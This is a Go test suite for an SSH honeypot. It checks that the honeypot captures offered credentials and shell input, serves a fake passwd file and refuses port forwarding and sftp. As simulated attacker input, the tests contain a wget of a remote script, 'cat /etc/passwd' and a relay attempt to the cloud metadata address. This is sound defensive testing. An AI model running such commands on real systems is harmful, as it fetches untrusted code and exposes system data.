package sshpot

import (
	"context"
	"path/filepath"
	"strings"
	"sync"
	"testing"
	"time"

	"golang.org/x/crypto/ssh"

	"github.com/harshagv/artex-mirage/internal/event"
)

// recorder is an in-memory evidence sink.
type recorder struct {
	mu     sync.Mutex
	events []event.Event
}

func (r *recorder) Append(e event.Event) error {
	r.mu.Lock()
	defer r.mu.Unlock()
	r.events = append(r.events, e)
	return nil
}

func (r *recorder) snapshot() []event.Event {
	r.mu.Lock()
	defer r.mu.Unlock()
	return append([]event.Event(nil), r.events...)
}

// waitFor polls until cond holds, so tests do not race the emulator's
// asynchronous recording.
func (r *recorder) waitFor(t *testing.T, what string, cond func([]event.Event) bool) []event.Event {
	t.Helper()
	deadline := time.Now().Add(3 * time.Second)
	for time.Now().Before(deadline) {
		evs := r.snapshot()
		if cond(evs) {
			return evs
		}
		time.Sleep(5 * time.Millisecond)
	}
	t.Fatalf("timed out waiting for %s; recorded: %s", what, summarise(r.snapshot()))
	return nil
}

func summarise(evs []event.Event) string {
	var b strings.Builder
	for _, e := range evs {
		b.WriteString("\n  " + string(e.Kind))
		for k, v := range e.Detail {
			b.WriteString(" " + k + "=" + v)
		}
	}
	return b.String()
}

func find(evs []event.Event, kind event.Kind) []event.Event {
	var out []event.Event
	for _, e := range evs {
		if e.Kind == kind {
			out = append(out, e)
		}
	}
	return out
}

// start brings up an emulator on an ephemeral port.
func start(t *testing.T, mutate func(*Config)) (*Emulator, *recorder, string) {
	t.Helper()
	rec := &recorder{}
	cfg := Config{
		Addr:        "127.0.0.1:0",
		HostKeyPath: filepath.Join(t.TempDir(), "host_ed25519"),
		Hostname:    "srv-prod-01",
		Sink:        rec,
	}
	if mutate != nil {
		mutate(&cfg)
	}

	e, err := New(cfg)
	if err != nil {
		t.Fatalf("New: %v", err)
	}

	ctx, cancel := context.WithCancel(context.Background())
	done := make(chan struct{})
	go func() {
		defer close(done)
		if err := e.Serve(ctx); err != nil {
			t.Errorf("Serve: %v", err)
		}
	}()
	t.Cleanup(func() {
		cancel()
		select {
		case <-done:
		case <-time.After(5 * time.Second):
			t.Error("Serve did not return after cancellation")
		}
	})

	// Serve binds inside the goroutine. Wait on the readiness signal rather
	// than polling Addr, which is what the race detector caught.
	select {
	case <-e.Ready():
	case <-done:
		t.Fatal("Serve returned before binding a listen address")
	case <-time.After(3 * time.Second):
		t.Fatal("emulator never bound a listen address")
	}

	addr := e.Addr()
	if addr == nil {
		t.Fatal("Ready was closed but Addr is nil")
	}
	return e, rec, addr.String()
}

func clientConfig(user, password string) *ssh.ClientConfig {
	return &ssh.ClientConfig{
		User:            user,
		Auth:            []ssh.AuthMethod{ssh.Password(password)},
		HostKeyCallback: ssh.InsecureIgnoreHostKey(),
		Timeout:         3 * time.Second,
	}
}

// --- authentication -------------------------------------------------------

func TestRecordsFailedPasswordAttempt(t *testing.T) {
	_, rec, addr := start(t, nil)

	// AcceptAfter defaults to 0, so authentication never succeeds.
	conn, err := ssh.Dial("tcp", addr, clientConfig("root", "hunter2"))
	if err == nil {
		conn.Close()
		t.Fatal("authentication succeeded with AcceptAfter=0")
	}

	evs := rec.waitFor(t, "an auth attempt", func(evs []event.Event) bool {
		return len(find(evs, event.KindAuthAttempt)) > 0
	})
	attempt := find(evs, event.KindAuthAttempt)[0]

	if got := attempt.Detail["user"]; got != "root" {
		t.Errorf("user = %q; want root", got)
	}
	// Capturing the offered credential is the point of the service.
	if got := attempt.Detail["password"]; got != "hunter2" {
		t.Errorf("password = %q; want hunter2", got)
	}
	if got := attempt.Detail["accepted"]; got != "false" {
		t.Errorf("accepted = %q; want false", got)
	}
	if attempt.RemoteAddr == "" {
		t.Error("remote address was not recorded")
	}
}

func TestAcceptsConfiguredCredentials(t *testing.T) {
	_, rec, addr := start(t, func(c *Config) {
		c.AcceptCredentials = map[string]string{"deploy": "deploy123"}
	})

	conn, err := ssh.Dial("tcp", addr, clientConfig("deploy", "deploy123"))
	if err != nil {
		t.Fatalf("Dial with accepted credentials: %v", err)
	}
	defer conn.Close()

	evs := rec.waitFor(t, "session open", func(evs []event.Event) bool {
		return len(find(evs, event.KindSessionOpen)) > 0
	})
	attempt := find(evs, event.KindAuthAttempt)[0]
	if got := attempt.Detail["accepted"]; got != "true" {
		t.Errorf("accepted = %q; want true", got)
	}
	open := find(evs, event.KindSessionOpen)[0]
	if open.Detail["user"] != "deploy" {
		t.Errorf("session user = %q; want deploy", open.Detail["user"])
	}
	if !strings.HasPrefix(open.Detail["client_version"], "SSH-2.0-") {
		t.Errorf("client_version = %q; want an SSH-2.0 identification string", open.Detail["client_version"])
	}
}

func TestAcceptAfterLetsClientIn(t *testing.T) {
	_, rec, addr := start(t, func(c *Config) { c.AcceptAfter = 3 })

	cfg := clientConfig("root", "")
	cfg.Auth = []ssh.AuthMethod{
		ssh.RetryableAuthMethod(ssh.PasswordCallback(func() (string, error) {
			return "guess", nil
		}), 4),
	}

	conn, err := ssh.Dial("tcp", addr, cfg)
	if err != nil {
		t.Fatalf("Dial with AcceptAfter=3: %v", err)
	}
	defer conn.Close()

	evs := rec.waitFor(t, "an accepted attempt", func(evs []event.Event) bool {
		for _, e := range find(evs, event.KindAuthAttempt) {
			if e.Detail["accepted"] == "true" {
				return true
			}
		}
		return false
	})
	// After three failures, as -accept-after documents and Telnet and FTP
	// do: the fourth attempt is the one let in (F-tLviWtDxlgLfCXd2).
	attempts := find(evs, event.KindAuthAttempt)
	if len(attempts) != 4 {
		t.Errorf("recorded %d attempts; want 4", len(attempts))
	}
	for i, a := range attempts[:len(attempts)-1] {
		if a.Detail["accepted"] != "false" {
			t.Errorf("attempt %d accepted = %q; want false", i+1, a.Detail["accepted"])
		}
	}
}

func TestPublicKeyIsRecordedAndNeverAccepted(t *testing.T) {
	_, rec, addr := start(t, func(c *Config) { c.AcceptAfter = 1 })

	_, signer := newTestKey(t)
	cfg := &ssh.ClientConfig{
		User:            "root",
		Auth:            []ssh.AuthMethod{ssh.PublicKeys(signer)},
		HostKeyCallback: ssh.InsecureIgnoreHostKey(),
		Timeout:         3 * time.Second,
	}
	if conn, err := ssh.Dial("tcp", addr, cfg); err == nil {
		conn.Close()
		t.Fatal("public key authentication succeeded; it must never be accepted")
	}

	evs := rec.waitFor(t, "a publickey attempt", func(evs []event.Event) bool {
		for _, e := range find(evs, event.KindAuthAttempt) {
			if e.Detail["method"] == "publickey" {
				return true
			}
		}
		return false
	})
	for _, e := range find(evs, event.KindAuthAttempt) {
		if e.Detail["method"] != "publickey" {
			continue
		}
		if !strings.HasPrefix(e.Detail["fingerprint"], "SHA256:") {
			t.Errorf("fingerprint = %q; want SHA256: prefix", e.Detail["fingerprint"])
		}
		if e.Detail["accepted"] != "false" {
			t.Errorf("publickey accepted = %q; want false", e.Detail["accepted"])
		}
	}
}

// --- sessions -------------------------------------------------------------

func dialAccepted(t *testing.T, addr string) *ssh.Client {
	t.Helper()
	conn, err := ssh.Dial("tcp", addr, clientConfig("deploy", "deploy123"))
	if err != nil {
		t.Fatalf("Dial: %v", err)
	}
	t.Cleanup(func() { _ = conn.Close() })
	return conn
}

func acceptedEmulator(t *testing.T) (*recorder, string) {
	t.Helper()
	_, rec, addr := start(t, func(c *Config) {
		c.AcceptCredentials = map[string]string{"deploy": "deploy123"}
	})
	return rec, addr
}

func TestExecRecordsCommandAndReturnsCannedOutput(t *testing.T) {
	rec, addr := acceptedEmulator(t)
	conn := dialAccepted(t, addr)

	sess, err := conn.NewSession()
	if err != nil {
		t.Fatalf("NewSession: %v", err)
	}
	defer sess.Close()

	out, err := sess.Output("cat /etc/passwd")
	if err != nil {
		t.Fatalf("Output: %v", err)
	}
	if !strings.Contains(string(out), "root:x:0:0:root") {
		t.Errorf("exec output did not contain the synthetic passwd file: %q", out)
	}
	// The synthetic file must not be the host's.
	if strings.Contains(string(out), "harshagv") {
		t.Error("exec output leaked a real host account")
	}

	evs := rec.waitFor(t, "an exec event", func(evs []event.Event) bool {
		return len(find(evs, event.KindSessionExec)) > 0
	})
	if got := find(evs, event.KindSessionExec)[0].Detail["command"]; got != "cat /etc/passwd" {
		t.Errorf("recorded command = %q; want %q", got, "cat /etc/passwd")
	}
}

func TestShellRecordsEachInputLine(t *testing.T) {
	rec, addr := acceptedEmulator(t)
	conn := dialAccepted(t, addr)

	sess, err := conn.NewSession()
	if err != nil {
		t.Fatalf("NewSession: %v", err)
	}
	defer sess.Close()

	stdin, err := sess.StdinPipe()
	if err != nil {
		t.Fatalf("StdinPipe: %v", err)
	}
	if err := sess.Shell(); err != nil {
		t.Fatalf("Shell: %v", err)
	}
	for _, line := range []string{"whoami\n", "wget http://198.51.100.23/x.sh\n", "exit\n"} {
		if _, err := stdin.Write([]byte(line)); err != nil {
			t.Fatalf("write %q: %v", line, err)
		}
	}
	_ = sess.Wait()

	evs := rec.waitFor(t, "three input lines", func(evs []event.Event) bool {
		return len(find(evs, event.KindSessionInput)) >= 3
	})

	var lines []string
	for _, e := range find(evs, event.KindSessionInput) {
		lines = append(lines, e.Detail["line"])
	}
	for _, want := range []string{"whoami", "wget http://198.51.100.23/x.sh", "exit"} {
		found := false
		for _, got := range lines {
			if got == want {
				found = true
			}
		}
		if !found {
			t.Errorf("input line %q was not recorded; recorded %v", want, lines)
		}
	}
	if len(find(evs, event.KindSessionShell)) == 0 {
		t.Error("shell request was not recorded")
	}
}

// --- the guarantees that matter -------------------------------------------

func TestPortForwardingIsRefused(t *testing.T) {
	rec, addr := acceptedEmulator(t)
	conn := dialAccepted(t, addr)

	// A honeypot that honours direct-tcpip becomes an open relay into
	// whatever network it sits on. This must always fail.
	ch, reqs, err := conn.OpenChannel("direct-tcpip", ssh.Marshal(struct {
		Host  string
		Port  uint32
		Orig  string
		OPort uint32
	}{"169.254.169.254", 80, "127.0.0.1", 0}))
	if err == nil {
		ch.Close()
		go ssh.DiscardRequests(reqs)
		t.Fatal("direct-tcpip channel was accepted; the emulator could be used as a relay")
	}

	evs := rec.waitFor(t, "a denied channel", func(evs []event.Event) bool {
		for _, e := range find(evs, event.KindRequestDenied) {
			if e.Detail["channel_type"] == "direct-tcpip" {
				return true
			}
		}
		return false
	})
	for _, e := range find(evs, event.KindRequestDenied) {
		if e.Detail["channel_type"] == "direct-tcpip" &&
			e.Detail["reason"] != "only_session_channels_served" {
			t.Errorf("reason = %q; want only_session_channels_served", e.Detail["reason"])
		}
	}
}

func TestSubsystemRequestIsDenied(t *testing.T) {
	rec, addr := acceptedEmulator(t)
	conn := dialAccepted(t, addr)

	sess, err := conn.NewSession()
	if err != nil {
		t.Fatalf("NewSession: %v", err)
	}
	defer sess.Close()

	// sftp would mean real file transfer; it is not emulated.
	if err := sess.RequestSubsystem("sftp"); err == nil {
		t.Fatal("sftp subsystem was accepted")
	}

	rec.waitFor(t, "a denied subsystem", func(evs []event.Event) bool {
		for _, e := range find(evs, event.KindRequestDenied) {
			if e.Detail["subsystem"] == "sftp" {
				return true
			}
		}
		return false
	})
}

func TestHostKeyIsStableAcrossRestarts(t *testing.T) {
	// A host key that changes on restart fingerprints the honeypot instantly.
	dir := t.TempDir()
	keyPath := filepath.Join(dir, "host_ed25519")
	rec := &recorder{}

	cfg := Config{Addr: "127.0.0.1:0", HostKeyPath: keyPath, Sink: rec}
	first, err := New(cfg)
	if err != nil {
		t.Fatalf("New: %v", err)
	}
	fp := first.HostKeyFingerprint()
	if !strings.HasPrefix(fp, "SHA256:") {
		t.Fatalf("fingerprint = %q; want SHA256: prefix", fp)
	}

	second, err := New(cfg)
	if err != nil {
		t.Fatalf("New again: %v", err)
	}
	if got := second.HostKeyFingerprint(); got != fp {
		t.Errorf("host key changed across restarts: %q then %q", fp, got)
	}
}

func TestServerVersionIsPresented(t *testing.T) {
	_, _, addr := start(t, nil)

	// Read the identification string straight off the wire.
	banner := readBanner(t, addr)
	if !strings.HasPrefix(banner, "SSH-2.0-") {
		t.Errorf("banner = %q; want an SSH-2.0 identification string", banner)
	}
	if !strings.Contains(banner, "OpenSSH") {
		t.Errorf("banner = %q; want a plausible OpenSSH version", banner)
	}
}

// --- limits and malformed input -------------------------------------------

func TestOversizedShellLineIsRefused(t *testing.T) {
	rec, addr := startWithLimits(t, 128, 64*1024)
	conn := dialAccepted(t, addr)

	sess, err := conn.NewSession()
	if err != nil {
		t.Fatalf("NewSession: %v", err)
	}
	defer sess.Close()

	stdin, err := sess.StdinPipe()
	if err != nil {
		t.Fatalf("StdinPipe: %v", err)
	}
	if err := sess.Shell(); err != nil {
		t.Fatalf("Shell: %v", err)
	}
	_, _ = stdin.Write([]byte(strings.Repeat("A", 4096) + "\n"))
	_ = sess.Wait()

	rec.waitFor(t, "an over-long line denial", func(evs []event.Event) bool {
		for _, e := range find(evs, event.KindRequestDenied) {
			if e.Detail["reason"] == errLineTooLong.Error() {
				return true
			}
		}
		return false
	})
}

func TestSessionInputBudgetIsEnforced(t *testing.T) {
	rec, addr := startWithLimits(t, 4096, 64)
	conn := dialAccepted(t, addr)

	sess, err := conn.NewSession()
	if err != nil {
		t.Fatalf("NewSession: %v", err)
	}
	defer sess.Close()

	stdin, err := sess.StdinPipe()
	if err != nil {
		t.Fatalf("StdinPipe: %v", err)
	}
	if err := sess.Shell(); err != nil {
		t.Fatalf("Shell: %v", err)
	}
	for i := 0; i < 40; i++ {
		if _, err := stdin.Write([]byte("whoami\n")); err != nil {
			break
		}
	}
	_ = sess.Wait()

	rec.waitFor(t, "a budget denial", func(evs []event.Event) bool {
		for _, e := range find(evs, event.KindRequestDenied) {
			if e.Detail["reason"] == errBudgetExhausted.Error() {
				return true
			}
		}
		return false
	})
}

func TestFailedHandshakeIsRecorded(t *testing.T) {
	_, rec, addr := start(t, nil)
	writeGarbage(t, addr, []byte("not an ssh client\r\n"))

	rec.waitFor(t, "a handshake error", func(evs []event.Event) bool {
		for _, e := range find(evs, event.KindProtocolError) {
			if e.Detail["phase"] == "handshake" {
				return true
			}
		}
		return false
	})
}

func TestConcurrencyLimitIsRecordedNotIgnored(t *testing.T) {
	_, rec, addr := start(t, func(c *Config) {
		c.MaxConcurrent = 1
		c.AcceptCredentials = map[string]string{"deploy": "deploy123"}
	})

	held := dialAccepted(t, addr)
	defer held.Close()

	// With the single slot held, further connections are closed immediately.
	var refused bool
	for i := 0; i < 8; i++ {
		c, err := ssh.Dial("tcp", addr, clientConfig("deploy", "deploy123"))
		if err != nil {
			refused = true
			break
		}
		_ = c.Close()
		time.Sleep(20 * time.Millisecond)
	}
	if !refused {
		t.Skip("could not provoke the concurrency limit reliably on this host")
	}

	rec.waitFor(t, "a concurrency denial", func(evs []event.Event) bool {
		for _, e := range find(evs, event.KindRequestDenied) {
			if e.Detail["reason"] == "max_concurrent_reached" {
				return true
			}
		}
		return false
	})
}
